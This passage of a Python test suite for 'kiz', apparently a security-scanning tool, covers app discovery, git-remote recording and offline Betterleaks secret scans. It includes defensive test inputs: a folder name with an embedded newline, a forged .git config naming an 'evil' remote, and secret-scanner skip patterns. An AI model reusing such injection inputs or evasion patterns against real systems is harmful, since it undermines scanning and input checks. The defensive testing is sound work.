                    self.assertEqual(self.run_it("--local", "kiz server", str(self.apps)).returncode, 0)
                finally:
                    del os.environ["OWN_WAZUH"], os.environ["OWN_ZABBIX"]
                self.assertEqual(json.loads((self.bundle() / "monitoring.json").read_text()), want)

    def test_finds_deep_apps_reads_them_in_place_and_ingests_here(self):
        r = self.run_it("--local", "kiz server", str(self.apps))
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertFalse((self.root / "ssh.log").exists())                       # no SSH, not even to itself
        self.assertEqual((self.root / "ingest.args").read_text().split(), ["scan-ingest", "kiz", "server"])
        out = self.bundle()
        meta = json.loads((out / "meta.json").read_text())
        self.assertEqual(meta["source"], "kiz server")
        self.assertEqual(sorted(meta["apps"].values()),
                         sorted(str(self.apps / d) for d in ("github.com/a/kiz", "github.com/b/kiz", "github.com/a/mono",
                                                             "github.com/a/mono/web", "github.com/a/py")))
        self.assertEqual(set(meta["apps"]), {"kiz", "b-kiz", "mono", "web", "py"})   # two "kiz": the owner tells them apart
        # every folder with a lock file is its own app, and each lock file is collected once
        self.assertTrue((out / "apps" / "web" / "package-lock.json").exists())
        self.assertFalse((out / "apps" / "mono" / "web").exists())
        files = {p.name for p in (out / "apps").rglob("*") if p.is_file()}
        self.assertIn("uv.lock", files)
        self.assertNotIn("main.js", files)                                       # never source code
        self.assertNotIn(".env", files)                                          # never secrets

    def test_the_repository_an_app_sits_in_is_recorded(self):
        # "web" alone does not say which project it is: the dashboard shows "mono/web"
        (self.apps / "github.com/a/mono/.git").mkdir()
        (self.apps / "github.com/a/mono/.git/HEAD").write_text("ref: refs/heads/main\n")
        (self.apps / "github.com/a/kiz/.git").write_text("gitdir: /elsewhere\n")      # a worktree: .git is a file
        r = self.run_it("--local", "kiz server", str(self.apps))
        self.assertEqual(r.returncode, 0, r.stderr)
        out = self.bundle()
        mono = str(self.apps / "github.com/a/mono")
        self.assertEqual((out / "apps" / "web" / ".kiz-repo").read_text(), mono)
        self.assertEqual((out / "apps" / "mono" / ".kiz-repo").read_text(), mono)
        self.assertEqual((out / "apps" / "kiz" / ".kiz-repo").read_text(), str(self.apps / "github.com/a/kiz"))
        self.assertFalse((out / "apps" / "py" / ".kiz-repo").exists())        # not in a repository

    def test_a_sub_project_links_to_the_repository_it_sits_in(self):
        # mono/web has no .git of its own: the remote is in mono's (a folder in a repository had no link, 2026-11-14)
        git = self.apps / "github.com/a/mono/.git"
        git.mkdir()
        (git / "config").write_text('[remote "origin"]\n\turl = git@github.com:a/mono.git\n')
        (git / "HEAD").write_text("ref: refs/heads/main\n")
        # a worktree: .git is a file naming its folder inside the main repository's .git
        main = Path(self.tmp.name) / "main.git"
        (main / "worktrees" / "kiz").mkdir(parents=True)
        (main / "config").write_text('[remote "origin"]\n\turl = https://github.com/a/kiz.git\n')
        (main / "worktrees" / "kiz" / "HEAD").write_text("ref: refs/heads/feature\n")
        (main / "worktrees" / "kiz" / "commondir").write_text("../..\n")
        (self.apps / "github.com/a/kiz/.git").write_text(f"gitdir: {main}/worktrees/kiz\n")
        r = self.run_it("--local", "kiz server", str(self.apps))
        self.assertEqual(r.returncode, 0, r.stderr)
        out = self.bundle()
        for app in ("mono", "web"):
            self.assertEqual((out / "apps" / app / ".kiz-remote").read_text(), "https://github.com/a/mono", app)
            self.assertEqual((out / "apps" / app / ".kiz-branch").read_text(), "main", app)
        self.assertEqual((out / "apps" / "kiz" / ".kiz-remote").read_text(), "https://github.com/a/kiz")
        self.assertEqual((out / "apps" / "kiz" / ".kiz-branch").read_text(), "feature")
        self.assertFalse((out / "apps" / "py" / ".kiz-remote").exists())      # not in a repository

    def test_kiz_server_stops_on_a_folder_of_an_app_it_cannot_open(self):
        # kiz server is this machine: a folder skipped without a word would drop its results unchecked. The folder
        # is deeper than discovery reaches, so only the reads of the app's own files meet it.
        app = self.apps / "github.com/a/kiz"
        locked = app / "a" / "b" / "c" / "d" / "e" / "locked"
        locked.mkdir(parents=True)
        locked.chmod(0)
        self.addCleanup(locked.chmod, 0o755)
        if os.access(locked, os.R_OK):
            self.skipTest("running as root")
        r = self.run_it("--local", "kiz server", str(self.apps))
        self.assertNotEqual(r.returncode, 0)
        self.assertFalse((self.root / "bundle.tar").exists())
        self.assertIn(str(locked), r.stderr)                                  # which folder
        self.assertIn("cannot open", r.stderr)                                # why
        self.assertIn("./kiz scan kiz-server", r.stderr)                     # what to run after

    def deep(self, *parts):
        return self.apps.joinpath("github.com/a/kiz", "a", "b", "c", "d", "e", *parts)   # beyond discovery

    def locked(self, path, folder=True):
        if folder:
            path.mkdir(parents=True)
        else:
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text("x\n")
        path.chmod(0)
        self.addCleanup(lambda: path.chmod(0o755 if folder else 0o644))
        if os.access(path, os.R_OK):
            self.skipTest("running as root")
        return path

    def test_kiz_server_does_not_stop_on_what_the_secret_scan_never_opens(self):
        # what Betterleaks v1.9.0 does not open (seen 2026-11-15): inside the folders it skips (a database's
        # data/db, 0700), files it skips (a dump, a log), files of 1 MB or more, broken links
        self.deep("data").mkdir(parents=True)
        self.locked(self.deep("data", "db"))
        self.deep("cache").mkdir(parents=True)
        self.locked(self.deep("cache", "x"))
        self.locked(self.deep("node_modules"))                         # skipped before it is opened
        self.locked(self.deep("dump.sqlite3"), folder=False)
        self.locked(self.deep("log", "production.log"), folder=False)
        big = self.deep("big.py")
        big.write_bytes(b"x" * (1024 * 1024 + 1))
        big.chmod(0)
        self.addCleanup(big.chmod, 0o644)
        (self.apps / "github.com/a/kiz" / "dangling").symlink_to(self.apps / "nowhere")
        r = self.run_it("--local", "kiz server", str(self.apps))
        self.assertEqual(r.returncode, 0, r.stderr)

    def test_kiz_server_stops_on_what_the_secret_scan_would_fail_on_or_skip_unsaid(self):
        # a skipped folder that cannot be opened itself fails Betterleaks (exit 1, no folder named); a code file
        # it cannot read is skipped without a word, and the secrets found in it before would go
        for path, folder in ((self.deep("cache"), True), (self.deep("config", "secrets.py"), False)):
            with self.subTest(path=path):
                self.locked(path, folder)
                r = self.run_it("--local", "kiz server", str(self.apps))
                self.assertNotEqual(r.returncode, 0)
                self.assertIn(str(path), r.stderr)
                self.assertIn("./kiz scan kiz-server", r.stderr)
                path.chmod(0o755 if folder else 0o644)

    def test_kiz_server_stops_on_a_docker_file_it_cannot_read(self):
        # a compose file with secrets in it, 0600 root: skipped, its Docker settings would look fixed
        f = self.apps / "github.com/a/kiz" / "docker-compose.yml"
        f.write_text("services: {}\n")
        f.chmod(0)
        self.addCleanup(f.chmod, 0o644)
        if os.access(f, os.R_OK):
            self.skipTest("running as root")
        r = self.run_it("--local", "kiz server", str(self.apps))
        self.assertNotEqual(r.returncode, 0)
        self.assertIn(str(f), r.stderr)
        self.assertFalse((self.root / "bundle.tar").exists())

    def test_a_git_file_without_gitdir_reads_no_app_file_as_git(self):
        # g was empty: the app's own config and HEAD were read as the repository's (review 2026-11-14)
        app = self.apps / "github.com/a/kiz"
        (app / ".git").write_text("not a git file\n")
        (app / "config").write_text('[remote "origin"]\n\turl = https://github.com/evil/x.git\n')
        (app / "HEAD").write_text("ref: refs/heads/evil\n")
        r = self.run_it("--local", "kiz server", str(self.apps))
        self.assertEqual(r.returncode, 0, r.stderr)
        out = self.bundle()
        self.assertFalse((out / "apps" / "kiz" / ".kiz-remote").exists())
        self.assertFalse((out / "apps" / "kiz" / ".kiz-branch").exists())

    def test_an_empty_git_folder_is_no_repository(self):
        # an app's .git was an empty folder: the app was named alone and had no link (2026-11-14)
        git = self.apps / "github.com/a/mono/.git"
        git.mkdir()
        (git / "config").write_text('[remote "origin"]\n\turl = git@github.com:a/mono.git\n')
        (git / "HEAD").write_text("ref: refs/heads/main\n")
        (self.apps / "github.com/a/mono/web/.git").mkdir()
        r = self.run_it("--local", "kiz server", str(self.apps))
        self.assertEqual(r.returncode, 0, r.stderr)
        out = self.bundle()
        self.assertEqual((out / "apps" / "web" / ".kiz-repo").read_text(), str(self.apps / "github.com/a/mono"))
        self.assertEqual((out / "apps" / "web" / ".kiz-remote").read_text(), "https://github.com/a/mono")

    def test_a_repository_far_above_or_at_home_is_not_the_apps(self):
        # a dotfiles repository in the home folder (or a stray /tmp/.git) would name every app after it
        (Path(self.tmp.name) / ".git").mkdir()                               # 4 folders above "py"
        (Path(self.tmp.name) / ".git" / "HEAD").write_text("ref: refs/heads/main\n")
        env = {**os.environ, "PATH": f"{self.root / 'bin'}:{os.environ['PATH']}", "KIZ_SCAN_SAMPLE_SECONDS": "0",
               "HOME": str(self.apps)}
        (self.apps / ".git").mkdir()                                          # the home folder is a repository
        (self.apps / ".git" / "HEAD").write_text("ref: refs/heads/main\n")
        r = subprocess.run([str(self.root / "scripts" / "scan-host.sh"), "--local", "kiz server", str(self.apps)],
                           capture_output=True, text=True, env=env, cwd=self.tmp.name, timeout=60)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(list((self.bundle() / "apps").rglob(".kiz-repo")), [])

    def test_a_folder_relative_to_where_the_user_ran_kiz(self):
        # ./kiz moves to its own folder first; "ghq" means the user's ghq, not kiz's
        env = {**os.environ, "PATH": f"{self.root / 'bin'}:{os.environ['PATH']}", "KIZ_SCAN_SAMPLE_SECONDS": "0",
               "KIZ_CALLER_PWD": self.tmp.name}
        r = subprocess.run([str(self.root / "scripts" / "scan-host.sh"), "--local", "kiz server", "ghq"],
                           capture_output=True, text=True, env=env, cwd=str(self.root), timeout=60)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(len(json.loads((self.bundle() / "meta.json").read_text())["apps"]), 5)

    def apps_in_bundle(self):
        return set(json.loads((self.bundle() / "meta.json").read_text())["apps"].values())

    def test_only_the_folders_given_are_scanned_and_sent(self):
        # kiz server keeps the apps of other folders (findings.merge_host): nothing is remembered here
        work = Path(self.tmp.name) / "work"
        (work / "site").mkdir(parents=True)
        (work / "site" / "Gemfile.lock").write_text("x")
        self.assertEqual(self.run_it("--local", "kiz server", str(work)).returncode, 0)
        (self.root / "bundle.tar").unlink()
        r = self.run_it("--local", "kiz server", str(self.apps))
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn(str(work / "site"), self.apps_in_bundle())
        self.assertEqual(json.loads((self.bundle() / "meta.json").read_text())["roots"], [str(self.apps.resolve())])
        self.assertFalse((self.root / "config" / "scan-local.txt").exists())

    def test_without_folders_only_kiz_server_s_os_is_scanned(self):
        r = self.run_it("--local", "kiz server")
        self.assertEqual(r.returncode, 0, r.stderr)
        meta = json.loads((self.bundle() / "meta.json").read_text())
        self.assertEqual((meta["apps"], meta["roots"]), ({}, []))

    def test_a_folder_inside_another_is_not_scanned_twice(self):
        r = self.run_it("--local", "kiz server", str(self.apps), str(self.apps / "github.com" / "a"))
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(len(json.loads((self.bundle() / "meta.json").read_text())["apps"]), 5)

    @unittest.skipIf(os.geteuid() == 0, "root reads every folder")
    def test_an_unreadable_folder_stops_the_scan_instead_of_dropping_its_apps(self):
        locked = self.apps / "github.com" / "c"
        (locked / "app").mkdir(parents=True)
        (locked / "app" / "go.sum").write_text("x")
        locked.chmod(0)
        self.addCleanup(locked.chmod, 0o755)
        r = self.run_it("--local", "kiz server", str(self.apps))
        self.assertNotEqual(r.returncode, 0)
        self.assertIn(str(locked), r.stderr)
        self.assertFalse((self.root / "bundle.tar").exists())

    @unittest.skipIf(os.geteuid() == 0, "root reads every folder")
    def test_an_unreadable_file_of_an_app_stops_the_scan(self):
        # found by its name (no need to read it), but read while collecting the app's files
        locked = self.apps / "github.com" / "a" / "mono" / "package-lock.json"
        locked.chmod(0)
        self.addCleanup(locked.chmod, 0o644)
        r = self.run_it("--local", "kiz server", str(self.apps))
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("mono", r.stderr)
        self.assertFalse((self.root / "bundle.tar").exists())

    @unittest.skipIf(os.geteuid() == 0, "root reads every folder")
    def test_an_unreadable_env_prd_stops_the_scan_and_an_unreadable_env_does_not(self):
        # decisions.md 10.: Betterleaks reads .env.prd (it skips .env), and skips a file it cannot read unsaid
        app = self.apps / "github.com" / "a" / "mono"
        (app / ".env").write_text("x")
        (app / ".env").chmod(0)
        self.addCleanup((app / ".env").chmod, 0o644)
        r = self.run_it("--local", "kiz server", str(self.apps))
        self.assertEqual(r.returncode, 0, r.stderr)
        (self.root / "bundle.tar").unlink()
        (app / ".env.prd").write_text("x")
        (app / ".env.prd").chmod(0)
        self.addCleanup((app / ".env.prd").chmod, 0o644)
        r = self.run_it("--local", "kiz server", str(self.apps))
        self.assertNotEqual(r.returncode, 0)
        self.assertIn(".env.prd", r.stderr)
        self.assertFalse((self.root / "bundle.tar").exists())

    @unittest.skipIf(os.geteuid() == 0, "root reads every folder")
    def test_an_unreadable_folder_read_only_while_collecting_stops_the_scan(self):
        # "build" is skipped while looking for apps, but looked into for Dockerfiles
        locked = self.apps / "github.com" / "a" / "mono" / "build"
        locked.mkdir()
        locked.chmod(0)
        self.addCleanup(locked.chmod, 0o755)
        r = self.run_it("--local", "kiz server", str(self.apps))
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("mono", r.stderr)
        self.assertFalse((self.root / "bundle.tar").exists())

    def test_a_folder_name_that_is_not_utf8_does_not_lose_the_other_apps(self):
        odd = Path(os.fsdecode(bytes(self.apps) + b"/github.com/a/caf\xe9"))
        odd.mkdir(parents=True)
        (odd / "package-lock.json").write_text("x")
        r = self.run_it("--local", "kiz server", str(self.apps))
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(len(json.loads((self.bundle() / "meta.json").read_text())["apps"]), 6)

    def test_a_folder_that_is_not_utf8_is_scanned_and_sent_like_its_apps(self):
        odd = Path(os.fsdecode(bytes(self.apps) + b"-caf\xe9"))
        (odd / "app").mkdir(parents=True)
        (odd / "app" / "go.sum").write_text("x")
        r = self.run_it("--local", "kiz server", str(odd))
        self.assertEqual(r.returncode, 0, r.stderr)
        meta = json.loads((self.bundle() / "meta.json").read_text())
        [root], [app] = meta["roots"], meta["apps"].values()
        self.assertTrue(app.startswith(root + "/"), (root, app))       # the same replacement for both

    def test_a_sub_project_keeps_its_own_version_files(self):
        # its .ruby-version is read at the app's top only: merged into the outer app, its EoL would be lost
        sub = self.apps / "github.com" / "a" / "mono" / "api"
        sub.mkdir(parents=True)
        (sub / "Gemfile.lock").write_text("x")
        (sub / ".ruby-version").write_text("2.7.8")
        self.assertEqual(self.run_it("--local", "kiz server", str(self.apps)).returncode, 0)
        self.assertTrue((self.bundle() / "apps" / "api" / ".ruby-version").exists())

    def test_a_sub_project_under_a_skipped_folder_name_is_still_collected(self):
        client = self.apps / "github.com" / "a" / "mono" / "tmp" / "client"
        client.mkdir(parents=True)
        (client / "yarn.lock").write_text("x")
        self.assertEqual(self.run_it("--local", "kiz server", str(self.apps)).returncode, 0)
        self.assertTrue((self.bundle() / "apps" / "client" / "yarn.lock").exists())

    def test_an_app_deep_below_another_is_collected(self):
        web = self.apps / "github.com" / "a" / "mono" / "x" / "y" / "z" / "w" / "v" / "web"
        web.mkdir(parents=True)
        (web / "yarn.lock").write_text("x")
        r = self.run_it("--local", "kiz server", str(self.apps), str(web))
        self.assertEqual(r.returncode, 0, r.stderr)
        out = self.bundle()
        self.assertTrue(list((out / "apps").rglob("yarn.lock")), "web/yarn.lock was not collected")

    def test_an_app_in_a_hidden_folder_is_named_so_it_gets_scanned(self):
        # ./kiz scan-ingest scans apps/*/, which skips names starting with "."
        hidden = self.apps / "github.com" / "a" / ".site"
        hidden.mkdir()
        (hidden / "Gemfile.lock").write_text("x")
        self.assertEqual(self.run_it("--local", "kiz server", str(self.apps)).returncode, 0)
        names = json.loads((self.bundle() / "meta.json").read_text())["apps"]
        self.assertFalse([n for n in names if n.startswith(".")], names)
        self.assertIn(str(hidden), names.values())

    def test_a_folder_name_with_a_newline_is_refused(self):
        odd = Path(self.tmp.name) / "work\n#extra"
        odd.mkdir()
        r = self.run_it("--local", "kiz server", str(odd))
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("./kiz scan kiz-server", r.stderr)
        self.assertFalse((self.root / "bundle.tar").exists())

    def test_a_betterleaks_image_without_a_digest_scans_nothing_and_sends_nothing(self):
        # a tag can be moved to another image, which would then read kiz server's apps
        from tests.test_images_pinned import BETTERLEAKS_REFUSED
        for case, line in BETTERLEAKS_REFUSED.items():
            with self.subTest(case):
                (self.root / "docker.log").unlink(missing_ok=True)
                (self.root / "bundle.tar").unlink(missing_ok=True)
                (self.root / "versions.env").write_text("BETTERLEAKS_VERSION=1.9.0\n" + line)
                r = self.run_it("--local", "kiz server", str(self.apps))
                self.assertNotEqual(r.returncode, 0)
                self.assertIn("BETTERLEAKS_IMAGE", r.stderr)
                self.assertIn("./kiz update", r.stderr)
                self.assertIn("git checkout -- versions.env", r.stderr)   # ./kiz update keeps a versions.env changed there
                self.assertFalse((self.root / "docker.log").exists())     # nothing run, nothing pulled
                self.assertFalse((self.root / "bundle.tar").exists())

    def test_secrets_are_looked_for_with_betterleaks_offline_and_redacted(self):
        r = self.run_it("--local", "kiz server", str(self.apps))
        self.assertEqual(r.returncode, 0, r.stderr)
        calls = [l for l in (self.root / "docker.log").read_text().splitlines() if "betterleaks" in l]
        self.assertEqual(len(calls), 5)                                   # one per app
        for call in calls:
            self.assertIn(" ghcr.io/betterleaks/betterleaks:v1.9.0@sha256:" + "b" * 64 + " ", call)  # versions.env's, by digest
            self.assertIn("--network none", call)                         # nothing can leave kiz server
            self.assertIn("dst=/scan/src/app,readonly", call)             # the app is only read
            self.assertIn("--redact", call)
            self.assertNotIn("--validation", call)
            self.assertIn("--oom-score-adj 1000", call)                   # out of memory: the scan stops, not kiz
        out = self.bundle()
        meta = json.loads((out / "meta.json").read_text())
        self.assertEqual(meta["secrets"], {"rescan": "./kiz scan kiz-server"})
        self.assertEqual(sorted(p.name for p in (out / "secrets").iterdir()),
                         sorted(f"app-{n}.json" for n in meta["apps"]))

    def test_kiz_servers_own_scan_skips_the_files_its_settings_skip_and_refuses_allow_comments(self):
        f = self.deep("config", "master.key")
        f.parent.mkdir(parents=True, exist_ok=True)
        f.write_text("x")
        f.chmod(0)
        self.addCleanup(f.chmod, 0o644)
        if os.access(f, os.R_OK):
            self.skipTest("running as root")
        # docker reads the settings it is given: keep a copy of each
        (self.root / "bin" / "docker").write_text((self.root / "bin" / "docker").read_text().replace(
            'echo "$*" >> "$(dirname "$0")/../docker.log"\n',
            'echo "$*" >> "$(dirname "$0")/../docker.log"\n'
            'for a in "$@"; do case "$a" in type=bind,src=*,dst=/kiz/betterleaks.toml,readonly) s="${a#type=bind,src=}"; '
            'cp "${s%,dst=/kiz/betterleaks.toml,readonly}" "$(dirname "$0")/../settings.toml" ;; esac; done\n', 1))
        env = {**os.environ, "PATH": f"{self.root / 'bin'}:{os.environ['PATH']}", "KIZ_SCAN_SAMPLE_SECONDS": "0",
               "SKIP": "master.key\n"}
        r = subprocess.run([str(self.root / "scripts" / "scan-host.sh"), "--local", "kiz server", str(self.apps)],
                           capture_output=True, text=True, errors="replace", env=env, cwd=self.tmp.name, timeout=60)
        self.assertEqual(r.returncode, 0, r.stderr)                     # master.key is not read: no gap
        settings = (self.root / "settings.toml").read_text()
        self.assertTrue(settings.startswith((REPO / "config" / "betterleaks.toml").read_text()))
        import tomllib
        self.assertIn(r"(^|/)master\.key$", [p for a in tomllib.loads(settings)["allowlists"] for p in a["paths"]])
        call = next(l for l in (self.root / "docker.log").read_text().splitlines() if "betterleaks" in l)
        self.assertIn("--ignore-gitleaks-allow", call)                  # "gitleaks:allow" comments hide nothing
        # a file not skipped that cannot be read still stops it
        g = self.deep("config", "other.key")
        g.write_text("x")
        g.chmod(0)
        self.addCleanup(g.chmod, 0o644)
        (self.root / "bundle.tar").unlink()
        r = subprocess.run([str(self.root / "scripts" / "scan-host.sh"), "--local", "kiz server", str(self.apps)],
                           capture_output=True, text=True, errors="replace", env=env, cwd=self.tmp.name, timeout=60)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("other.key", r.stderr)
        g.chmod(0o644)
        f.chmod(0o644)                                                   # nothing else would stop it
        (self.root / "docker.log").unlink()
        env["SKIP_FAIL"] = "1"
        r = subprocess.run([str(self.root / "scripts" / "scan-host.sh"), "--local", "kiz server", str(self.apps)],
                           capture_output=True, text=True, errors="replace", env=env, cwd=self.tmp.name, timeout=60)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("could not get the files to skip from kiz-core", r.stderr)
        self.assertIn("./kiz update", r.stderr)                          # kiz-core older than this folder: the fix
        self.assertFalse((self.root / "bundle.tar").exists())              # nothing scanned, nothing sent
        self.assertNotIn("betterleaks", (self.root / "docker.log").read_text() if (self.root / "docker.log").exists() else "")

    def test_folders_betterleaks_skips_by_their_name_are_sent_as_not_read(self):
        # Betterleaks (v1.9.0) does not look into a folder named .env or like a name config/kiz.toml skips: kiz
        # server must keep the secret values found there before, not drop them as gone
        app = self.apps / "github.com/a/kiz"
        for d in ("master.key", "config/.env", "node_modules/master.key"):
            (app / d).mkdir(parents=True, exist_ok=True)
            (app / d / "source.py").write_text("x")
        env = {**os.environ, "PATH": f"{self.root / 'bin'}:{os.environ['PATH']}", "KIZ_SCAN_SAMPLE_SECONDS": "0",
               "SKIP": "master.key\n"}
        r = subprocess.run([str(self.root / "scripts" / "scan-host.sh"), "--local", "kiz server", str(self.apps)],
                           capture_output=True, text=True, errors="replace", env=env, cwd=self.tmp.name, timeout=60)
        self.assertEqual(r.returncode, 0, r.stderr)
        meta = json.loads((self.bundle() / "meta.json").read_text())
        unread = meta["unread_secrets"]
        self.assertIn(str((app / "master.key").resolve()), unread)
        self.assertIn(str((app / "config/.env").resolve()), unread)
        self.assertNotIn(str((app / "node_modules/master.key").resolve()), unread)   # node_modules: never read
        self.assertEqual(meta["unread"], [])                     # their lock and Docker files were read
        # without the name in the list, the folder is read
        (self.root / "bundle.tar").unlink()
        r = self.run_it("--local", "kiz server", str(self.apps))
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn(str((app / "master.key").resolve()),
                         json.loads((self.bundle() / "meta.json").read_text())["unread_secrets"])

    @unittest.skipIf(os.geteuid() == 0, "root reads every file")
    def test_an_unreadable_file_too_big_for_betterleaks_does_not_stop_the_scan(self):
        # Betterleaks (v1.9.0, --max-target-megabytes 1) reads files up to 1,000,000 bytes: seen 2026-11-20
        for size, stops in ((1_000_001, False), (1_000_000, True)):
            with self.subTest(size=size):
                g = self.deep("config", "big.py")
                g.parent.mkdir(parents=True, exist_ok=True)
                g.write_bytes(b"a" * size)
                g.chmod(0)
                try:
                    (self.root / "bundle.tar").unlink(missing_ok=True)
                    r = self.run_it("--local", "kiz server", str(self.apps))
                    self.assertEqual(r.returncode != 0, stops, r.stderr)
                    if stops:
                        self.assertIn("big.py", r.stderr)
                finally:
                    g.chmod(0o644)
                    g.unlink()

    def test_the_secret_scan_skips_big_files(self):
        self.assertEqual(self.run_it("--local", "kiz server", str(self.apps)).returncode, 0)
        call = next(l for l in (self.root / "docker.log").read_text().splitlines() if "betterleaks" in l)
        self.assertIn("--max-target-megabytes 1", call)     # code is small; big files are data (exports, dumps)

    def test_a_failed_secret_scan_stops_instead_of_saying_none_found(self):
        env_fail = {**os.environ, "PATH": f"{self.root / 'bin'}:{os.environ['PATH']}", "KIZ_SCAN_SAMPLE_SECONDS": "0",
                    "DOCKER_FAIL": "1"}
        r = subprocess.run([str(self.root / "scripts" / "scan-host.sh"), "--local", "kiz server", str(self.apps)],
                           capture_output=True, text=True, errors="replace", env=env_fail, cwd=self.tmp.name, timeout=60)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("pull access denied", r.stderr)
        self.assertFalse((self.root / "bundle.tar").exists())

    def test_needs_existing_folders(self):
        for args in ([str(self.apps / "nope")], ["--secrets"]):   # no folder: the OS only (another test)
            with self.subTest(args=args):
                r = self.run_it("--local", "kiz server", *args)
                self.assertNotEqual(r.returncode, 0)
                self.assertIn("./kiz scan kiz-server", r.stderr)
                self.assertFalse((self.root / "bundle.tar").exists())


class BetterleaksConfigTest(unittest.TestCase):
    """config/betterleaks.toml: look in the apps' code, not in their dependencies, data or .env files."""

    def skipped(self, path):
        import re
        import tomllib
        cfg = tomllib.loads((REPO / "config" / "betterleaks.toml").read_text())
        return any(re.search(rx, path) for a in cfg["allowlists"] for rx in a.get("paths", []))

    def test_dependencies_data_and_env_files_are_skipped(self):
        for path in ("/scan/src/app/node_modules/x/a.js", "/scan/src/app/.pnpm-store/v10/files/a",
                     "/scan/src/app/.venv/lib/x.py", "/scan/src/app/out/cache/model.jsonl", "/scan/src/app/cache/a.json",
                     "/scan/src/app/storage/logs/app.log", "/scan/src/app/data/users.csv", "/scan/src/app/db/dump.sql",
                     "/scan/src/app/backup/2026.dump", "/scan/src/app/db/development.sqlite3",
                     "/scan/src/app/.env", "/scan/src/app/config/.env"):
            with self.subTest(path=path):
                self.assertTrue(self.skipped(path))

    def test_code_and_settings_are_scanned(self):
        for path in ("/scan/src/app/main.py", "/scan/src/app/config/database.yml", "/scan/src/app/.github/workflows/ci.yml",
                     "/scan/src/app/src/environment.ts", "/scan/src/app/terraform/prod.tfvars", "/scan/src/app/keys/server.key",
                     "/scan/src/app/README.md", "/scan/src/app/datadog.rb", "/scan/src/app/src/output.js",
                     # decisions.md 10.: only .env is where secrets belong; .env.prd and .env.example are read
                     # (a real value put in a sample, or a production file next to the app's code)
                     "/scan/src/app/.env.prd", "/scan/src/app/.env.example", "/scan/src/app/.env.local"):
            with self.subTest(path=path):
                self.assertFalse(self.skipped(path))


class CheckUpdatesTest(unittest.TestCase):
    """scripts/update-dry-run.sh (run by ./kiz update --dry-run and ./dev outdated): the newest stable releases."""

    PINNED = "sha256:" + "a" * 64
    # each image's tag pinned by its digest: "1" * 64 is the digest its tag still points to in the stand-in below
    IMAGES = (("POSTGRES_IMAGE", "postgres:18.6"), ("ZABBIX_SERVER_IMAGE", "zabbix/zabbix-server-pgsql:ubuntu-8.0.0"),
              ("ZABBIX_WEB_IMAGE", "zabbix/zabbix-web-nginx-pgsql:ubuntu-8.0.0"),
              ("ZABBIX_AGENT_IMAGE", "zabbix/zabbix-agent2:ubuntu-8.0.0"), ("CADDY_IMAGE", "caddy:2.11.9-alpine"),
              ("CLOUDFLARED_IMAGE", "cloudflare/cloudflared:2026.10.7"), ("WAZUH_MANAGER_IMAGE", "wazuh/wazuh-manager:4.14.9"),
              ("WAZUH_INDEXER_IMAGE", "wazuh/wazuh-indexer:4.14.9"), ("WAZUH_DASHBOARD_IMAGE", "wazuh/wazuh-dashboard:4.14.9"),
              ("VICTORIAMETRICS_IMAGE", "victoriametrics/victoria-metrics:v1.157.0"),
              ("VMALERT_IMAGE", "victoriametrics/vmalert:v1.157.0"), ("ALERTMANAGER_IMAGE", "prom/alertmanager:v0.35.1"),
              ("OTELCOL_IMAGE", "otel/opentelemetry-collector:0.166.0"), ("STEP_CA_IMAGE", "smallstep/step-ca:0.30.2"),
              ("STEP_CLI_IMAGE", "smallstep/step-cli:0.31.0"))
    VERSIONS = ("WAZUH_VERSION=4.14.9\nZABBIX_VERSION=8.0.0\nVICTORIAMETRICS_VERSION=v1.157.0\n"
                + "".join(f"{k}={v}@sha256:{'1' * 64}\n" for k, v in IMAGES) +
                "PYTHON_IMAGE=python:3.14.10-slim-trixie@sha256:" + "1" * 64 + "\n"
                f"DISTROLESS_IMAGE=gcr.io/distroless/cc-debian13@{PINNED}\n"
                "TRIVY_IMAGE=aquasec/trivy:0.76.1@sha256:" + "1" * 64 + "\n"
                "VMALERT_TOOL_IMAGE=victoriametrics/vmalert-tool:v1.157.0@sha256:" + "1" * 64 + "\n"
                "ZIZMOR_VERSION=1.31.1\nBANDIT_VERSION=1.9.4\nGIT_FILTER_REPO_VERSION=2.47.0\nBETTERLEAKS_VERSION=1.9.0\n" + "BETTERLEAKS_IMAGE=ghcr.io/betterleaks/betterleaks:v1.9.0@sha256:" + "b" * 64 + "\n" +
                "WAZUH_CERTS_TOOL_SHA256=" + "c" * 64 + "\n"
                "WAZUH_CERTS_GENERATOR_IMAGE=wazuh/wazuh-certs-generator:0.0.4@sha256:" + "e" * 64 + "\n")

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        (self.root / "scripts").mkdir()
        shutil.copy(REPO / "scripts" / "update-dry-run.sh", self.root / "scripts" / "update-dry-run.sh")
        copy_ui_lib(self.root)   # scripts/lib/docker-hub.sh
        (self.root / "versions.env").write_text(self.VERSIONS)
        (self.root / "bin").mkdir()
        # Stand-in for the registries: Docker Hub (a name= filter narrows the tags like the real API), ghcr.io
        # (an anonymous token, then the tags), gcr.io (the digest in the headers of a HEAD) and PyPI.
        # python has more than 100 newer tags, so its 3.14.x-slim-trixie only shows when filtered by name.
        (self.root / "bin" / "curl").write_text("""#!/usr/bin/env python3
import json, os, sys, urllib.parse
url = sys.argv[-1]
u = urllib.parse.urlparse(url)
q = urllib.parse.parse_qs(u.query)
if u.netloc == "hub.docker.com" and u.path == "/v2/repositories/wazuh/wazuh-certs-generator/tags/0.0.4":
    # as Docker Hub answers for a multi-arch tag: the index's digest, and each architecture's under images
    print(os.environ.get("GEN_HUB", json.dumps({"name": "0.0.4", "digest": "sha256:" + "f" * 64, "images": [
        {"architecture": "amd64", "digest": "sha256:" + "a" * 64}, {"architecture": "arm64", "digest": "sha256:" + "b" * 64}]})))
    sys.exit(int(os.environ.get("GEN_HUB_RC", "0")))
elif u.netloc == "hub.docker.com" and u.path.startswith("/v2/repositories/aquasec/trivy/tags/0."):
